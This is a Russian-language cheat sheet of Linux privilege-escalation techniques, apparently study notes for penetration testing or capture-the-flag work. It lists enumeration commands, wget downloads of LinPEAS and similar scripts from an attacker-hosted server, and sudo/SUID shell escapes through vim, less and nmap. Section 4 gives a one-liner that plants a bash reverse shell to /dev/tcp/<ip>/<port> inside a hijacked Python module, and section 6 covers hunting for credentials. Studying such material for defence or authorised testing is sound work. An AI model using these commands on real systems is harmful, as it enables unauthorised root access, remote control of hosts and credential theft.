[← назад](README.md)

# Linux Privilege Escalation

## 1. Ручная энумерация системы

### Идентификация системы
```bash
hostname
```
Значение может быть сброшено/бессмысленным, но иногда прямо выдаёт роль
машины в сети (например `SQL-PROD-01`).

```bash
uname -a
```
Версия ядра — искать известные kernel-эксплойты под неё.

```bash
cat /proc/version
```
Версия ядра + иногда инфа о компиляторе (GCC), которым оно собрано.

```bash
cat /etc/issue
```
Ещё один источник версии ОС (как и `uname`/`/proc/version` — может быть
подделан, поэтому смотреть все источники сразу).

### Процессы
```bash
ps                 # процессы текущей оболочки
ps -A               # все процессы
ps axjf              # дерево процессов
ps aux               # все процессы всех юзеров + кто запустил (a=all, u=user, x=без tty)
```
Колонки `ps`: `PID` (id процесса), `TTY` (терминал), `TIME` (CPU-время, не
аптайм), `CMD` (команда/бинарник, без аргументов).

### Переменные окружения
```bash
env
```
Смотреть `PATH` — если там есть компилятор/интерпретатор (например
Python) или перезаписываемая директория — потенциал для code execution /
PATH hijacking.

### Права sudo
```bash
sudo -l
```
Список команд, которые текущий юзер может запускать от root через sudo —
см. раздел «Эксплуатация sudo/SUID» ниже.

### Скрытые файлы
```bash
ls -la
```
Всегда с `-la` — иначе легко пропустить скрытый файл вроде `.secret.txt`.

### Текущий юзер / другие юзеры
```bash
id
id <username>        # то же самое, но для другого пользователя
```

### Список пользователей системы
```bash
cat /etc/passwd
cut -d: -f1 /etc/passwd                 # только имена — для brute force листов
grep home /etc/passwd                   # только реальные юзеры (с домашней папкой), без системных
```

### История команд
```bash
history
cat ~/.bash_history
```
Иногда там остаются пароли/команды с кредами, введённые ранее.

### Сеть — интерфейсы и маршруты
```bash
ifconfig
ip addr
ip route
```
Проверить, не является ли машина точкой пивота в другую сеть (несколько
интерфейсов, например `eth0`/`tun0`/`tun1`).

### Сеть — соединения (netstat)
```bash
netstat -a            # все сокеты (слушающие + установленные)
netstat -at            # только TCP
netstat -au            # только UDP
netstat -l             # порты в режиме LISTEN
netstat -s             # статистика по протоколам
netstat -tp            # соединения + имя сервиса + PID
netstat -tlp           # слушающие порты + сервис + PID
netstat -i             # статистика по интерфейсам
netstat -ano           # all sockets, no name resolution, timers (частый вариант из write-up'ов)
```
Процесс, которым владеет другой юзер, в выводе `netstat` может не
показывать PID/имя программы без повышенных прав — с root'а эта колонка
раскрывается.

### find — поиск файлов и потенциальных векторов privesc
```bash
# поиск по имени
find . -name flag1.txt
find /home -name flag1.txt
find / -type d -name config

# права доступа
find / -type f -perm 0777                  # файлы, доступные всем на r/w/x
find / -perm a=x                            # исполняемые файлы
find / -perm -u=s -type f 2>/dev/null       # SUID-бит (см. раздел ниже)

# владелец, время изменения/доступа, размер
find /home -user frank
find / -mtime 10                            # изменён за последние 10 дней
find / -atime 10                            # открыт за последние 10 дней
find / -cmin -60                            # изменён за последний час
find / -amin -60                            # открыт за последний час
find / -size 50M
find / -size +100M                          # больше 100 MB (+/- работают как операторы сравнения)

# writable/executable директории (три эквивалентных варианта)
find / -writable -type d 2>/dev/null
find / -perm -222 -type d 2>/dev/null
find / -perm -o w -type d 2>/dev/null
find / -perm -o x -type d 2>/dev/null       # world-executable директории

# доступные языки/компиляторы на хосте
find / -name perl*
find / -name python*
find / -name gcc*
```
`find` часто сыплет ошибками доступа в stderr — почти всегда стоит
добавлять `-type f 2>/dev/null` (или просто `2>/dev/null`) для чистого
вывода.

## 2. Автоматизированные инструменты энумерации

Экономят время, но могут пропустить какой-то вектор — не заменяют ручной
просмотр полностью. Какой инструмент запустится, зависит от окружения
цели (например Python-скрипт не запустится, если на хосте нет Python) —
стоит знать несколько, а не полагаться на один.

| Инструмент | Репозиторий |
|---|---|
| LinPEAS | https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS |
| LinEnum | https://github.com/rebootuser/LinEnum |
| LES (Linux Exploit Suggester) | https://github.com/mzet-/linux-exploit-suggester |
| Linux Smart Enumeration (lse) | https://github.com/diego-treitos/linux-smart-enumeration |
| Linux Priv Checker | https://github.com/linted/linuxprivchecker |

Типовой запуск (доставка через локальный HTTP-сервер, см. также
[Foothold → доставка файлов](../05-foothold/README.md)):
```bash
# на атакующей машине
python -m http.server

# на цели
wget http://<attacker-ip>:8000/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh

# LinEnum
wget http://<attacker-ip>:8000/LinEnum.sh
chmod +x LinEnum.sh
./LinEnum.sh -t                      # -t = thorough

# Linux Exploit Suggester
wget http://<attacker-ip>:8000/les.sh
chmod +x les.sh
./les.sh

# Linux Smart Enumeration
wget http://<attacker-ip>:8000/lse.sh
chmod +x lse.sh
./lse.sh -l1                         # уровень детализации 0/1/2
```

## 3. Эксплуатация sudo/SUID

sudo-права → GTFOBins. Примеры из практики:
```bash
sudo vim
# внутри:
:!bash

sudo less /etc/profile
# !/bin/bash   (escape внутри pager'а)

nmap --interactive
# внутри:
!sh
```
Для любого бинарника из `sudo -l` или найденного SUID — проверять его на
[GTFOBins](https://gtfobins.github.io/) на известный способ эскалации.

SUID/SGID бинарники:
```bash
find / -perm -4000 -type f 2>/dev/null
find / -type f \( -perm -4000 -o -perm -2000 \) -exec ls -la {} + 2>/dev/null
```

## 4. Перехват через перезаписываемые Python-модули/PATH
Если непривилегированный скрипт запускается от имени другого пользователя
через `sudo -u <user> python3 <script>` и в PATH можно подложить свой модуль
(например, `shutil.py`, который импортируется этим скриптом) —
подмена модуля даёт code execution от имени целевого юзера:
```bash
echo "import os;os.system(\"bash -c 'bash -i >& /dev/tcp/<ip>/<port> 0>&1'\")" > /usr/lib/python3.8/shutil.py
```

## 5. Python os.setuid (если процесс/бинарник даёт запуск python с root)
```python
import os
os.setuid(0)
os.system('whoami')
os.system('sh')
```

## 6. Password/key hunting
```bash
cat ~/.bash_history
find / -name "*.txt" -o -name "*config*" 2>/dev/null | grep -vi proc
cat /etc/crontab; ls -la /etc/cron.d/
```
